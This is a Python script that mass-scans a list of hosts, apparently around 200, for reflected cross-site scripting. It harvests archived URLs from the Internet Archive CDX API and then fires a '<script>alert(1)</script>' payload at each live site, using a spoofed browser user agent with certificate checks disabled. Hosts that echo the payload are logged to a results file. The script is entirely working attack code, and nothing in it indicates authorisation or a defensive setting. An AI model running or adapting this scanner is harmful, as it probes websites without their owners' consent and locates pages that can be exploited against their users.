import json, requests, urllib3, time, re
from urllib.parse import urljoin

urllib3.disable_warnings()
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
hosts = json.load(open('/tmp/wien_200_hosts.json'))
print(f"Archive.org scan on {len(hosts)} hosts...")

payload = "<script>alert(1)</script>"
found = []
for host in hosts:
    # CDX API
    cdx = f"http://web.archive.org/cdx/search/cdx?url={host}/*&output=json&limit=50&fl=original"
    try:
        r = requests.get(cdx, timeout=15)
        if r.status_code != 200:
            continue
        data = r.json()
        if len(data) <= 1:
            continue
        urls = set(row[0] for row in data[1:] if row)
        for url in list(urls)[:10]:
            # Test with XSS payload
            test_url = url + ("&" if "?" in url else "?") + "q=" + requests.utils.quote(payload)
            try:
                r2 = requests.get(test_url, headers={"User-Agent": UA}, verify=False, timeout=8, allow_redirects=True)
                if payload in r2.text:
                    found.append({"host": host, "url": test_url})
                    print(f"  [ARCHIVE HOT] {host}")
            except:
                pass
    except:
        pass
    time.sleep(0.5)

print(f"\nTotal found: {len(found)}")
json.dump(found, open('/tmp/wien_archive2_results.json','w'), indent=2)
